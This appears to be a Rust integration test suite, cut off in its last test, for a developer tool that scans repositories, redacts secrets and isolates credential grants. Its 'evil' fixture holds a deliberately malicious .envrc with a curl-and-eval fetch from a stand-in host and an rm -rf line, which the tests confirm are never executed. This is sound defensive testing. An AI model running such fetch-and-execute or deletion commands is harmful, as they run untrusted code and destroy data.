//! `sig dev` end to end on synthetic fixtures: the eighteen classes the federation must hold,
//! plus the proof that discovery never executes a malicious `.envrc`. No real credential, no
//! real secret store: providers here are `sh` printing a fixed string, and a missing one.

use serde_json::Value;
use std::path::{Path, PathBuf};
use std::process::Command;

const CANARY: &str = "ghp_CANARYSECRETVALUE0123456789abcdef";
const LITERAL: &str = "s3cr3t-literal-value-never-shown";

struct Fx {
    _tmp: tempfile::TempDir,
    root: PathBuf,
    home: PathBuf,
    gitconfig: PathBuf,
    canaries: PathBuf,
}

fn git(gitconfig: &Path, dir: &Path, args: &[&str]) {
    let o = Command::new("git")
        .args([
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@example.invalid",
            "-c",
            "init.defaultBranch=main",
        ])
        .args(args)
        .current_dir(dir)
        .env("GIT_CONFIG_GLOBAL", gitconfig)
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .output()
        .unwrap();
    assert!(
        o.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&o.stderr)
    );
}

fn write(p: &Path, text: &str) {
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, text).unwrap();
}

fn repo(fx: &Fx, rel: &str, files: &[(&str, &str)], commit: &[&str]) -> PathBuf {
    let d = fx.root.join(rel);
    std::fs::create_dir_all(&d).unwrap();
    git(&fx.gitconfig, &d, &["init", "-q"]);
    for (f, t) in files {
        write(&d.join(f), t);
    }
    if !commit.is_empty() {
        let mut a = vec!["add", "-f"];
        a.extend_from_slice(commit);
        git(&fx.gitconfig, &d, &a);
        git(&fx.gitconfig, &d, &["commit", "-q", "-m", "fixture"]);
    }
    d
}

fn fixture() -> Fx {
    let tmp = tempfile::tempdir().unwrap();
    let base = std::fs::canonicalize(tmp.path()).unwrap();
    let root = base.join("dev");
    let home = base.join("sighome");
    let canaries = base.join("canaries");
    std::fs::create_dir_all(&root).unwrap();
    std::fs::create_dir_all(&canaries).unwrap();
    let gitconfig = base.join("gitconfig");
    write(&base.join("global-ignore"), "*.key\n");
    write(
        &gitconfig,
        &format!(
            "[core]\n\texcludesFile = {}\n",
            base.join("global-ignore").display()
        ),
    );
    let fx = Fx {
        _tmp: tmp,
        root,
        home,
        gitconfig,
        canaries,
    };
    let c = fx.canaries.display().to_string();

    // a: plain repository with .envrc, tool pins in conflict, a literal secret export, a
    // credential-bearing remote, a tracked secret file, negation in .gitignore
    let a = repo(
        &fx,
        "a",
        &[
            (".envrc", &format!(
                "use asdf\nexport API_TOKEN={LITERAL}\nexport GH_TOKEN=\"$(security find-generic-password -s fixture.a.gh -w)\"\nexport SHARED_MODE=alpha\nsource_env_if_exists .envrc.local\n")),
            (".envrc.local", &format!("export LOCAL_SECRET={CANARY}\n")),
            (".tool-versions", "nodejs 20.1.0\n"),
            (".nvmrc", "22.0.0\n"),
            (".gitignore", ".env*\n!.env.example\n*.pem\n!keep.pem\n"),
            (".env.example", "DATABASE_URL=postgres://user:pass@localhost/db\nPORT=4000\n"),
            (".env.local", &format!("TOKEN={CANARY}\n")),
            ("keep.pem", "-----BEGIN PRIVATE KEY-----\nfixture\n"),
            ("global.key", "fixture\n"),
            ("config/credentials.json", &format!("{{\"token\": \"{CANARY}\"}}\n")),
            ("justfile", "test:\n    cargo test\nbuild:\n    cargo build\nlint:\n    echo majordomus\n"),
            ("sub/.gitignore", "local-only.secret\n"),
            ("sub/local-only.secret", "x\n"),
        ],
        &[".gitignore", "justfile", ".envrc", ".tool-versions", "config/credentials.json"],
    );
    git(
        &fx.gitconfig,
        &a,
        &[
            "remote",
            "add",
            "origin",
            &format!("https://user:{CANARY}@example.invalid/a.git"),
        ],
    );
    // nested repository inside a, and a linked worktree of a
    repo(
        &fx,
        "a/vendor/inner",
        &[("Makefile", "all:\n\techo\n")],
        &["Makefile"],
    );
    git(
        &fx.gitconfig,
        &a,
        &[
            "worktree",
            "add",
            "-q",
            "-b",
            "feat",
            &fx.root.join("a-wt/feat").display().to_string(),
        ],
    );

    // b: same variable name as a, other value; its own grant
    repo(
        &fx,
        "b",
        &[
            (".envrc", "export SHARED_MODE=beta\n"),
            ("justfile", "test:\n\techo\nbuild:\n\techo\n"),
            (".tool-versions", "nodejs 18.0.0\n"),
        ],
        &[],
    );
    // c: grant on a provider whose command is missing
    repo(&fx, "c", &[("justfile", "test:\n\techo\n")], &[]);
    // client/x: another tenant
    repo(
        &fx,
        "client/x",
        &[("package.json", "{\"scripts\": {\"test\": \"jest\"}}")],
        &[],
    );
    // evil: a malicious .envrc that must never run, and a malformed one
    repo(&fx, "evil", &[
        (".envrc", &format!(
            "touch {c}/envrc-ran\neval \"$(curl -s https://example.invalid/x)\"\nexport X=$(touch {c}/subshell-ran)\nif true; then\n  rm -rf {c}\nfi\nfoo() {{\n  touch {c}/fn-ran\n}}\nexport =\n'unterminated\n")),
        ("sub/.envrc.example", &format!("touch {c}/example-ran\n")),
    ], &[]);
    // symlinks: a loop inside the root, an escape outside it, a broken one
    std::os::unix::fs::symlink(&fx.root, fx.root.join("b/loop")).unwrap();
    std::os::unix::fs::symlink("/etc", fx.root.join("b/outside")).unwrap();
    std::os::unix::fs::symlink(fx.root.join("nowhere"), fx.root.join("b/broken")).unwrap();
    // an inaccessible directory
    let locked = fx.root.join("b/locked");
    std::fs::create_dir_all(&locked).unwrap();
    write(&locked.join(".envrc"), "export HIDDEN=1\n");
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o000)).unwrap();

    // the private overlay: tenants, grants, a fake provider and a missing one
    write(
        &fx.home.join("dev/federation.yaml"),
        r#"
providers:
  - {id: fake, class: credential, command: sh, detect: 'NEVER_MATCHES_0', resolve: [sh, -c, 'printf resolved-%s {reference}'], probe: [sh, -c, 'exit 0']}
  - {id: absent, class: credential, command: sig-absent-tool-xyz, detect: 'NEVER_MATCHES_1', resolve: [sig-absent-tool-xyz, '{reference}']}
tenants:
  - {glob: 'client/*', tenant: client}
grants:
  - {repo: a, tenant: personal, env: A_TOKEN, provider: fake, reference: a-ref}
  - {repo: a, tenant: personal, env: OLD_TOKEN, provider: fake, reference: old, expires: '2000-01-01'}
  - {repo: b, tenant: personal, env: B_TOKEN, provider: fake, reference: b-ref}
  - {repo: c, tenant: personal, env: C_TOKEN, provider: absent, reference: c-ref}
  - {repo: client/x, tenant: personal, env: X_TOKEN, provider: fake, reference: x-ref}
"#,
    );
    fx
}

impl Drop for Fx {
    fn drop(&mut self) {
        use std::os::unix::fs::PermissionsExt;
        let _ = std::fs::set_permissions(
            self.root.join("b/locked"),
            std::fs::Permissions::from_mode(0o755),
        );
    }
}

fn sig(fx: &Fx, args: &[&str], env: &[(&str, &str)]) -> (i32, String, String) {
    let o = Command::new(env!("CARGO_BIN_EXE_sig"))
        .args(args)
        .env("SIG_HOME", &fx.home)
        .env("SIG_DEV_ROOT", &fx.root)
        .env("GIT_CONFIG_GLOBAL", &fx.gitconfig)
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .envs(env.iter().copied())
        .output()
        .unwrap();
    (
        o.status.code().unwrap_or(-1),
        String::from_utf8_lossy(&o.stdout).into(),
        String::from_utf8_lossy(&o.stderr).into(),
    )
}

fn json(s: &str) -> Value {
    serde_json::from_str(s).unwrap_or_else(|e| panic!("{e}: {s}"))
}

fn scan(fx: &Fx) -> Value {
    let (code, out, err) = sig(fx, &["dev", "scan"], &[]);
    assert_eq!(code, 0, "{out}{err}");
    json(&out)
}

fn registry(fx: &Fx) -> Value {
    json(&std::fs::read_to_string(fx.home.join("dev/registry.json")).unwrap())
}

fn findings(reg: &Value, kind: &str) -> Vec<String> {
    reg["body"]["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|f| f["kind"] == kind)
        .map(|f| {
            format!(
                "{}|{}",
                f["repo"].as_str().unwrap(),
                f["detail"].as_str().unwrap()
            )
        })
        .collect()
}

fn no_secret_anywhere(fx: &Fx, extra: &str) {
    for f in ["registry.json", "registry.md", "registry.body.json"] {
        let t = std::fs::read_to_string(fx.home.join("dev").join(f)).unwrap();
        assert!(
            !t.contains(CANARY) && !t.contains(LITERAL) && !t.contains("pass@"),
            "{f} leaks a secret"
        );
    }
    for e in std::fs::read_dir(fx.home.join("evidence"))
        .into_iter()
        .flatten()
        .flatten()
    {
        let t = std::fs::read_to_string(e.path()).unwrap();
        assert!(
            !t.contains(CANARY) && !t.contains("resolved-"),
            "evidence leaks"
        );
    }
    assert!(!extra.contains(CANARY) && !extra.contains(LITERAL) && !extra.contains("resolved-"));
}

#[test]
fn c01_nested_repositories() {
    let fx = fixture();
    scan(&fx);
    let r = registry(&fx);
    assert_eq!(r["body"]["repos"]["a/vendor/inner"]["nested_in"], "a");
    assert_eq!(
        r["body"]["repos"]["a/vendor/inner"]["tasks"]["make"][0],
        "all"
    );
}

#[test]
fn c02_git_worktrees() {
    let fx = fixture();
    scan(&fx);
    let r = registry(&fx);
    assert_eq!(r["body"]["repos"]["a-wt/feat"]["kind"], "worktree");
    assert_eq!(r["body"]["repos"]["a"]["git"]["worktrees"], 1);
    assert_eq!(r["body"]["repos"]["a-wt/feat"]["git"]["branch"], "feat");
    assert_eq!(r["body"]["repos"]["a-wt/feat"]["git"]["primary"], "a");
    // the worktree's tracked secret repeats its primary's: folded, reported once
    assert!(findings(&r, "tracked-secret-file")
        .iter()
        .any(|f| f.starts_with("a|")));
    assert!(!findings(&r, "tracked-secret-file")
        .iter()
        .any(|f| f.starts_with("a-wt/feat|")));
    assert!(r["body"]["findings_folded"].as_u64().unwrap() >= 1);
}

#[test]
fn c01b_depth_counts_from_the_nearest_repository() {
    let fx = fixture();
    // nine levels of directories, then a repository: found, because search depth restarts
    // at each repository boundary only inside repositories, and the walk root's search depth
    // is four, so a repository nested deep inside another repository is still found
    let deep = "a/l1/l2/l3/l4/l5/l6/deeprepo";
    repo(&fx, deep, &[("justfile", "x:\n\techo\n")], &[]);
    write(
        &fx.root
            .join("a/l1/l2/l3/l4/l5/l6/l7/l8/l9/l10/.tool-versions"),
        "ruby 3.3.0\n",
    );
    scan(&fx);
    let r = registry(&fx);
    assert!(
        r["body"]["repos"].get(deep).is_some(),
        "a nested repository within the depth is found"
    );
    assert!(
        r["body"]["walk"]["truncated_dirs"].as_u64().unwrap() >= 1,
        "the over-deep tree is counted"
    );
    assert!(
        r["body"]["repos"]["a"]["toolchains"].get("ruby").is_none(),
        "and not walked"
    );
}

#[test]
fn c03_symlink_loops_are_not_followed() {
    let fx = fixture();
    let s = scan(&fx);
    let w = &registry(&fx)["body"]["walk"];
    assert_eq!(
        (
            w["symlinks_inside"].as_u64(),
            w["symlinks_outside"].as_u64(),
            w["symlinks_broken"].as_u64()
        ),
        (Some(1), Some(1), Some(1))
    );
    assert!(
        s["summary"]["walk"]["dirs"].as_u64().unwrap() < 200,
        "a loop would explode the walk"
    );
    assert!(!registry(&fx)["body"]["repos"]
        .as_object()
        .unwrap()
        .keys()
        .any(|k| k.contains("loop")));
}

#[test]
fn c04_inaccessible_directories_are_listed() {
    if Command::new("id")
        .arg("-u")
        .output()
        .map(|o| o.stdout == b"0\n")
        .unwrap_or(false)
    {
        return; // root reads everything
    }
    let fx = fixture();
    scan(&fx);
    assert_eq!(
        registry(&fx)["body"]["walk"]["inaccessible"],
        serde_json::json!(["b/locked"])
    );
}

#[test]
fn c05_conflicting_runtime_versions() {
    let fx = fixture();
    scan(&fx);
    let r = registry(&fx);
    assert_eq!(
        r["body"]["capabilities"]["repository:a"]["status"],
        "conflict"
    );
    assert_eq!(findings(&r, "toolchain-conflict").len(), 1);
    let div = &r["body"]["duplications"]["toolchain_versions"]["nodejs"];
    assert_eq!(div.as_object().unwrap().len(), 3, "20.1.0, 22.0.0, 18.0.0");
}

#[test]
fn c06_conflicting_environment_variables_stay_per_repository() {
    let fx = fixture();
    scan(&fx);
    let (code, out, _) = sig(&fx, &["dev", "diff", "a", "b"], &[]);
    assert_eq!(code, 0);
    let d = json(&out);
    assert!(
        !out.contains("alpha") && !out.contains("beta"),
        "values never shown"
    );
    assert!(d["differences"]["env_names"]["a"]
        .as_array()
        .unwrap()
        .iter()
        .any(|n| n == "API_TOKEN"));
    // activating a never brings b's variables or grants
    let dump = fx.canaries.join("env-a.txt");
    let cmd = format!("env > {}", dump.display());
    let (code, out, err) = sig(&fx, &["dev", "activate", "a", "--", "sh", "-c", &cmd], &[]);
    assert_eq!(code, 0, "{out}{err}");
    let env = std::fs::read_to_string(&dump).unwrap();
    assert!(
        env.contains("SIG_REPO=a\n")
            && !env.contains("B_TOKEN")
            && !env.contains("SHARED_MODE=beta")
    );
}

#[test]
fn c07_malformed_envrc_is_reported_not_fatal() {
    let fx = fixture();
    scan(&fx);
    let r = registry(&fx);
    let e = &r["body"]["repos"]["evil"]["envrc"][0];
    assert_eq!(e["review_required"], true);
    assert!(findings(&r, "envrc-needs-review")
        .iter()
        .any(|f| f.starts_with("evil|")));
}

#[test]
fn c08_dynamic_shell_stays_opaque() {
    let fx = fixture();
    scan(&fx);
    let e = &registry(&fx)["body"]["repos"]["evil"]["envrc"][0];
    assert_eq!(e["confidence"], "low");
    let kinds: Vec<&str> = e["lines"]
        .as_array()
        .unwrap()
        .iter()
        .map(|l| l["statement"]["kind"].as_str().unwrap())
        .collect();
    assert!(kinds.contains(&"opaque"), "{kinds:?}");
    // `eval "$(curl …)"`: no known provider produces it, so it stays opaque
    let eval = e["lines"]
        .as_array()
        .unwrap()
        .iter()
        .find(|l| l["line"] == 2)
        .unwrap();
    assert_eq!(eval["statement"]["kind"], "opaque", "{eval}");
    let x = e["lines"]
        .as_array()
        .unwrap()
        .iter()
        .find(|l| l["statement"]["name"] == "X")
        .unwrap();
    assert_eq!(x["statement"]["value"], "command");
}

#[test]
fn c09_gitignore_negation_nested_and_global_rules() {
    let fx = fixture();
    scan(&fx);
    let r = registry(&fx);
    let a = &r["body"]["repos"]["a"];
    let sf: Vec<(String, bool)> = a["secret_files"]
        .as_array()
        .unwrap()
        .iter()
        .map(|s| {
            (
                s["path"].as_str().unwrap().to_string(),
                s["ignored"].as_bool().unwrap(),
            )
        })
        .collect();
    assert!(
        sf.contains(&(".env.local".into(), true)),
        "`.env*` ignores it: {sf:?}"
    );
    assert!(
        sf.contains(&("keep.pem".into(), false)),
        "`!keep.pem` re-includes it"
    );
    assert!(
        sf.contains(&("global.key".into(), true)),
        "the global excludesFile ignores it"
    );
    assert!(
        sf.contains(&("sub/local-only.secret".into(), true)),
        "the nested .gitignore ignores it"
    );
    assert!(
        !sf.iter().any(|(p, _)| p == ".env.example"),
        "templates are exempt"
    );
    assert!(findings(&r, "secret-file-not-ignored")
        .contains(&"a|keep.pem exists and git would not ignore it".to_string()));
    // must-ignore probes: a ignores .env, b ignores nothing
    assert!(!a["not_ignored"]
        .as_array()
        .unwrap()
        .iter()
        .any(|p| p == ".env"));
    assert!(r["body"]["repos"]["b"]["not_ignored"]
        .as_array()
        .unwrap()
        .iter()
        .any(|p| p == ".env"));
}

#[test]
fn c10_tracked_sensitive_files_are_detected_without_reading_them() {
    let fx = fixture();
    scan(&fx);
    let r = registry(&fx);
    assert!(findings(&r, "tracked-secret-file")
        .iter()
        .any(|f| f.starts_with("a|config/credentials.json")));
    no_secret_anywhere(&fx, "");
}

#[test]
fn c11_missing_credential_provider_blocks_activation() {
    let fx = fixture();
    scan(&fx);
    let r = registry(&fx);
    assert_eq!(
        r["body"]["capabilities"]["provider:absent"]["status"],
        "unavailable"
    );
    let ran = fx.canaries.join("c-ran");
    let (code, _, err) = sig(
        &fx,
        &["dev", "activate", "c", "--", "touch", ran.to_str().unwrap()],
        &[],
    );
    assert_eq!(code, 2, "{err}");
    assert!(
        err.contains("C_TOKEN") && !ran.exists(),
        "nothing runs when a grant cannot resolve"
    );
}

#[test]
fn c12_no_cross_project_secret_access() {
    let fx = fixture();
    scan(&fx);
    let (_, out, _) = sig(&fx, &["dev", "activate", "b"], &[]);
    let plan = json(&out);
    let grants = plan["plan"]["layers"][4]["variables"].as_array().unwrap();
    assert_eq!(grants.len(), 1);
    assert_eq!(grants[0]["env"], "B_TOKEN");
    let dump = fx.canaries.join("env-b.txt");
    let cmd = format!("env > {}", dump.display());
    let (code, out, _) = sig(
        &fx,
        &["dev", "activate", "b", "--", "sh", "-c", &cmd],
        &[("PARENT_SECRET_TOKEN", CANARY)],
    );
    assert_eq!(code, 0);
    let env = std::fs::read_to_string(&dump).unwrap();
    assert!(
        env.contains("B_TOKEN=resolved-b-ref"),
        "the grant reaches its own child"
    );
    assert!(
        !env.contains("A_TOKEN") && !env.contains(CANARY),
        "no other project's grant, no caller secret"
    );
    no_secret_anywhere(&fx, &out);
}

#[test]
fn c13_tenant_isolation() {
    let fx = fixture();
    scan(&fx);
    let r = registry(&fx);
    assert_eq!(r["body"]["repos"]["client/x"]["tenant"], "client");
    let (_, out, _) = sig(&fx, &["dev", "activate", "client/x"], &[]);
    let layer = &json(&out)["plan"]["layers"][4];
    assert!(layer["variables"].as_array().unwrap().is_empty());
    assert!(layer["refused"][0]["reason"]
        .as_str()
        .unwrap()
        .contains("tenant `personal`"));
    // an expired grant is refused as well
    let (_, out, _) = sig(&fx, &["dev", "activate", "a"], &[]);
    assert!(out.contains("expired 2000-01-01"));
}

#[test]
fn c14_capability_verification_is_never_inferred() {
    let fx = fixture();
    scan(&fx);
    let r = registry(&fx);
    // referenced and installed is CONFIGURED, never VERIFIED, until a verification passed
    let kc = &r["body"]["capabilities"]["provider:keychain"];
    assert!(kc["status"] == "configured" || kc["status"] == "unavailable");
    assert!(!r["body"]["capabilities"]
        .as_object()
        .unwrap()
        .values()
        .any(|c| c["status"] == "verified"));
    // with AlgoGlyph available, verify computes the order and only then marks VERIFIED
    let algoglyph = std::env::var("HOME")
        .map(|h| Path::new(&h).join(".local/share/algoglyph/current/algoglyph-mcp.mjs"))
        .unwrap();
    let cfg = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../share/config.example.yaml");
    if !algoglyph.exists() || Command::new("node").arg("--version").output().is_err() {
        eprintln!("skip: AlgoGlyph not installed");
        return;
    }
    std::fs::copy(cfg, fx.home.join("config.yaml")).unwrap();
    // b pins nodejs 18.0.0, installed here; a's 20.1.0 and 22.0.0 are not, and must not block b
    let installs = fx.canaries.parent().unwrap().join("installs");
    std::fs::create_dir_all(installs.join("nodejs/18.0.0")).unwrap();
    let overlay = fx.home.join("dev/federation.yaml");
    let mut o = std::fs::read_to_string(&overlay).unwrap();
    o.push_str(&format!("toolchain_installs: ['{}']\n", installs.display()));
    std::fs::write(&overlay, o).unwrap();
    let (code, out, err) = sig(&fx, &["dev", "scan"], &[]);
    assert_eq!(code, 0, "{out}{err}");
    let (code, out, err) = sig(&fx, &["dev", "verify", "b"], &[]);
    assert!(code == 0 || code == 10, "{out}{err}");
    let v = json(&out);
    assert_eq!(v["plan"]["independent_check"], "pass");
    let order: Vec<&str> = v["order"]
        .as_array()
        .unwrap()
        .iter()
        .map(|x| x.as_str().unwrap())
        .collect();
    assert!(
        order.contains(&"toolchain:nodejs@18.0.0") && !order.iter().any(|o| o.contains("20.1.0")),
        "{order:?}"
    );
    let pin = v["results"]
        .as_array()
        .unwrap()
        .iter()
        .find(|r| r["id"] == "toolchain:nodejs@18.0.0")
        .unwrap();
    assert_eq!(pin["result"], "passed", "b's own pin verifies on its own");
    assert_eq!(
        v["order"].as_array().unwrap().last().unwrap(),
        "repository:b",
        "the repository comes last"
    );
    // the verification of a repository is evidence that names it, with its domain beside it
    let verified: Vec<Value> = std::fs::read_dir(fx.home.join("evidence"))
        .unwrap()
        .flat_map(|e| {
            std::fs::read_to_string(e.unwrap().path())
                .unwrap()
                .lines()
                .map(json)
                .collect::<Vec<_>>()
        })
        .filter(|l| l["step"] == "dev.verify")
        .collect();
    assert_eq!(verified.len(), 1, "{verified:?}");
    assert_eq!(
        (&verified[0]["repo"], &verified[0]["domain"]),
        (&Value::from("b"), &Value::from("personal"))
    );
    let after = registry(&fx);
    assert_eq!(
        after["body"]["capabilities"]["command:direnv"]["status"],
        if after["body"]["capabilities"]["command:direnv"]["evidence"]
            .to_string()
            .contains("not on PATH")
        {
            "unavailable"
        } else {
            "verified"
        }
    );
    assert_ne!(
        after["body"]["capabilities"]["repository:b"]["status"], "verified",
        "b's .envrc is not allowed"
    );
}

#[test]
fn c15_secret_bearing_output_is_redacted() {
    let fx = fixture();
    let s = scan(&fx);
    let r = registry(&fx);
    assert_eq!(
        r["body"]["repos"]["a"]["git"]["remotes"][0],
        "https://example.invalid/a.git"
    );
    let a_envrc = &r["body"]["repos"]["a"]["envrc"][0];
    assert!(findings(&r, "envrc-literal-secret")
        .iter()
        .any(|f| f.contains("API_TOKEN")));
    assert!(
        a_envrc.to_string().contains("fixture.a.gh"),
        "the keychain reference is kept, it is not a secret"
    );
    let names: Vec<String> = r["body"]["repos"]["a"]["env_templates"][".env.example"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n.as_str().unwrap().to_string())
        .collect();
    assert_eq!(names, ["DATABASE_URL", "PORT"]);
    let (_, inspect, _) = sig(&fx, &["dev", "inspect", "a"], &[]);
    let (_, doctor, _) = sig(&fx, &["dev", "doctor"], &[]);
    no_secret_anywhere(&fx, &format!("{s}{inspect}{doctor}"));
    assert!(
        !inspect.contains(fx.home.parent().unwrap().to_str().unwrap())
            || !inspect.contains("/Users/")
    );
}

#[test]
fn c16_registry_is_deterministic() {
    let fx = fixture();
    let one = scan(&fx)["summary"]["digest"].clone();
    let two = scan(&fx)["summary"]["digest"].clone();
    assert_eq!(one, two);
    let reg = registry(&fx);
    let body = serde_json::to_string(&reg["body"]).unwrap();
    assert_eq!(reg["digest"].as_str().unwrap(), sha256(&body));
}

fn sha256(s: &str) -> String {
    let o = Command::new("shasum")
        .args(["-a", "256"])
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
        .and_then(|mut c| {
            use std::io::Write;
            c.stdin.take().unwrap().write_all(s.as_bytes())?;
            c.wait_with_output()
        })
        .unwrap();
    String::from_utf8_lossy(&o.stdout)
        .split_whitespace()
        .next()
        .unwrap()
        .to_string()
}

fn tree_digest(dir: &Path, out: &mut Vec<String>) {
    let Ok(rd) = std::fs::read_dir(dir) else {
        return;
    };
    let mut es: Vec<_> = rd.flatten().collect();
    es.sort_by_key(|e| e.path());
    for e in es {
        let p = e.path();
        let m = std::fs::symlink_metadata(&p).unwrap();
        if m.is_dir() {
            tree_digest(&p, out);
        } else if m.is_file() {
            out.push(format!(
                "{} {}",
                p.display(),
                sha256(&String::from_utf8_lossy(&std::fs::read(&p).unwrap()))
            ));
        }
    }
}

#[test]
fn c17_repeated_scans_are_idempotent_and_change_nothing() {
    let fx = fixture();
    let mut before = vec![];
    tree_digest(&fx.root, &mut before);
    scan(&fx);
    scan(&fx);
    let mut after = vec![];
    tree_digest(&fx.root, &mut after);
    assert_eq!(before, after, "a scan writes nothing under the root");
    let prev = json(&std::fs::read_to_string(fx.home.join("dev/registry.prev.json")).unwrap());
    assert_eq!(prev["digest"], registry(&fx)["digest"]);
}

#[test]
fn c18_rollback_restores_the_previous_registry() {
    let fx = fixture();
    let first = scan(&fx)["summary"]["digest"].clone();
    write(&fx.root.join("c/.tool-versions"), "python 3.12.0\n");
    let second = scan(&fx)["summary"]["digest"].clone();
    assert_ne!(first, second);
    let (code, out, _) = sig(&fx, &["dev", "rollback"], &[]);
    assert_eq!(code, 0);
    assert_eq!(json(&out)["rolled_back_to"], first);
    // the checksum file follows the rolled-back registry, so the governed check still holds
    let d = fx.home.join("dev");
    let sum = Command::new("shasum")
        .args(["-a", "256", "-c", "registry.sha256"])
        .current_dir(&d)
        .output()
        .unwrap();
    assert!(
        sum.status.success(),
        "{}",
        String::from_utf8_lossy(&sum.stdout)
    );
    assert!(std::fs::read_to_string(d.join("registry.sha256"))
        .unwrap()
        .starts_with(first.as_str().unwrap()));
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        // a registry left by an older version with wider rights is narrowed by the swap
        std::fs::set_permissions(
            d.join("registry.prev.json"),
            std::fs::Permissions::from_mode(0o644),
        )
        .unwrap();
    }
    // a second rollback returns to the newer registry
    let (_, out, _) = sig(&fx, &["dev", "rollback"], &[]);
    assert_eq!(json(&out)["rolled_back_to"], second);
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        for f in ["registry.json", "registry.prev.json"] {
            let mode = std::fs::metadata(d.join(f)).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode, 0o600, "{f} is {mode:o}");
        }
    }
    // an edited registry is refused, never trusted
    let p = fx.home.join("dev/registry.json");
    let t = std::fs::read_to_string(&p)
        .unwrap()
        .replacen("\"personal\"", "\"tampered\"", 1);
    std::fs::write(&p, t).unwrap();
    let (code, _, err) = sig(&fx, &["dev", "list"], &[]);
    assert_eq!(code, 2);
    assert!(err.contains("digest mismatch"));
}

#[test]
fn c19_a_malicious_envrc_is_never_executed() {
    let fx = fixture();
    scan(&fx);
    for args in [
        vec!["dev", "inspect", "evil"],
        vec!["dev", "doctor"],
        vec!["dev", "activate", "evil"],
        vec!["dev", "list"],
    ] {
        sig(&fx, &args, &[]);
    }
    // running a command in the repository withholds the unapproved .envrc
    let (code, out, err) = sig(&fx, &["dev", "activate", "evil", "--", "true"], &[]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(json(&out)["plan"]["layers"][2]["applies"] == false);
    for c in ["envrc-ran", "subshell-ran", "fn-ran", "example-ran"] {
        assert!(
            !fx.canaries.join(c).exists(),
            "{c}: the .envrc was executed"
        );
    }
    assert!(fx.canaries.exists(), "the `rm -rf` in the .envrc never ran");
}

#[test]
fn c20_a_governed_scan_always_closes_its_task_and_only_its_own() {
    if Command::new("majordomus")
        .arg("--version")
        .output()
        .is_err()
    {
        eprintln!("skip: majordomus not installed");
        return;
    }
    let fx = fixture();
    let cfg = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../share/config.example.yaml");
    std::fs::copy(cfg, fx.home.join("config.yaml")).unwrap();
    let (code, out, err) = sig(&fx, &["setup"], &[]);
    assert_eq!(code, 0, "{out}{err}");
    // two governed scans in a row: the first closed its task, so the second can start one
    for _ in 0..2 {
        let s = scan(&fx);
        assert_eq!(s["outcome"], "completed", "{s}");
        assert!(
            s["governance"]["task"].as_str().unwrap().starts_with("t-"),
            "{s}"
        );
        assert_eq!(s["governance"]["finish_exit"], 0, "{s}");
    }
    // a task this scan did not start (left active by someone else) is never finished by it
    let ledger = fx.home.join("ledger");
    let foreign = Command::new("majordomus")
        .args(["start", "someone else's task", "--scope", "elsewhere"])
        .current_dir(&ledger)
        .output()
        .unwrap();
    assert!(
        foreign.status.success(),
        "{}",
        String::from_utf8_lossy(&foreign.stderr)
    );
    let (code, out, _) = sig(&fx, &["dev", "scan"], &[]);
    let s = json(&out);
    assert_eq!(code, 10, "{out}");
    assert_eq!(s["outcome"], "failed");
    assert!(
        s["governance"]["start_refused"]
            .as_str()
            .unwrap()
            .contains("active"),
        "{s}"
    );
    let current =
        std::fs::read_to_string(ledger.join(".ai/local/state/current.yaml")).unwrap_or_default();
    assert!(
        current.contains("someone else"),
        "the foreign task is still active: {current}"
    );
}

#[test]
fn c05b_a_system_pin_is_present_only_when_its_command_is_on_path() {
    let fx = fixture();
    let repo = fx.root.join("sys");
    std::fs::create_dir_all(&repo).unwrap();
    git(&fx.gitconfig, &repo, &["init", "-q"]);
    // `sh` is on PATH everywhere; no tool named like this one is
    std::fs::write(
        repo.join(".tool-versions"),
        "sh system\nnosuchtool-sig system\n",
    )
    .unwrap();
    scan(&fx);
    let r = registry(&fx);
    let caps = &r["body"]["capabilities"];
    assert_eq!(
        caps["toolchain:sh@system"]["status"], "available",
        "{}",
        caps["toolchain:sh@system"]
    );
    assert_eq!(
        caps["toolchain:nosuchtool-sig@system"]["status"],
        "unavailable"
    );
}

#[test]
fn c19b_an_unknown_option_is_refused_and_kind_filters() {
    let fx = fixture();
    scan(&fx);
    let (code, _, err) = sig(&fx, &["dev", "capabilities", "--kinds", "provider"], &[]);
    assert_ne!(code, 0, "an unknown option is refused, never ignored");
    assert!(err.contains("unknown option --kinds"), "{err}");
    let (code, out, err) = sig(&fx, &["dev", "capabilities", "--kind", "provider"], &[]);
    assert_eq!(code, 0, "{out}{err}");
    let ids: Vec<String> = json(&out)
        .as_array()
        .unwrap()
        .iter()
        .map(|c| c["id"].as_str().unwrap().to_string())
        .collect();
    assert!(
        !ids.is_empty() && ids.iter().all(|i| i.starts_with("provider:")),
        "{ids:?}"
    );
}

#[test]
fn c11b_a_provider_verifies_by_reachability_and_each_reference_never_a_value() {
    let fx = fixture();
    // a stand-in provider: `probe` answers 1 (declared ok), and only `present.item` exists
    let overlay = fx.home.join("dev/federation.yaml");
    let line = concat!(
        "  - {id: fakevault, class: credential, command: sh, ",
        "detect: 'fakevault\\s+get\\s+([a-z.]+)', probe: [sh, -c, 'exit 1'], ok_exit: [0, 1], ",
        "probe_reference: [sh, -c, 'case {reference} in present.*) exit 0;; esac; exit 44']}\n",
    );
    let o = std::fs::read_to_string(&overlay).unwrap().replacen(
        "providers:\n",
        &format!("providers:\n{line}"),
        1,
    );
    std::fs::write(&overlay, o).unwrap();
    repo(
        &fx,
        "vaulted",
        &[(
            ".envrc",
            "export A=$(fakevault get present.item)\nexport B=$(fakevault get gone.item)\n",
        )],
        &[],
    );
    // verify orders its checks with AlgoGlyph, which a hosted CI runner does not have
    let algoglyph = std::env::var("HOME")
        .map(|h| Path::new(&h).join(".local/share/algoglyph/current/algoglyph-mcp.mjs"))
        .unwrap();
    if !algoglyph.exists() || Command::new("node").arg("--version").output().is_err() {
